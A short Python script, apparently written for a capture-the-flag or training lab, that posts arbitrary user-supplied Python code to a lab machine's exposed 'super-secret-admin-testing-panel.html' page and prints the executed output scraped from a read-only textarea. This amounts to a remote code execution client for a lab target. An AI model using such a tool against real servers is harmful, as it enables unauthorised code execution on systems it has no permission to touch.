#!/usr/bin/env python3
"""Envia Python ao painel do laboratório e imprime a saída do textarea."""

import argparse
from html.parser import HTMLParser
from urllib.parse import urlencode
from urllib.request import Request, urlopen


class Output(HTMLParser):
    def __init__(self):
        super().__init__()
        self.ready = False
        self.parts = []

    def handle_starttag(self, tag, attrs):
        if tag == "textarea" and ("readonly", None) in attrs:
            self.ready = True

    def handle_endtag(self, tag):
        if tag == "textarea":
            self.ready = False

    def handle_data(self, data):
        if self.ready:
            self.parts.append(data)


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("ip", help="IP da Lab Machine")
    parser.add_argument("code", help="código Python enviado ao painel")
    args = parser.parse_args()
    body = urlencode({"code": args.code}).encode()
    request = Request(
        f"http://{args.ip}/super-secret-admin-testing-panel.html", data=body
    )
    with urlopen(request, timeout=20) as response:
        page = response.read().decode("utf-8", "replace")
    output = Output()
    output.feed(page)
    print("".join(output.parts))


if __name__ == "__main__":
    main()
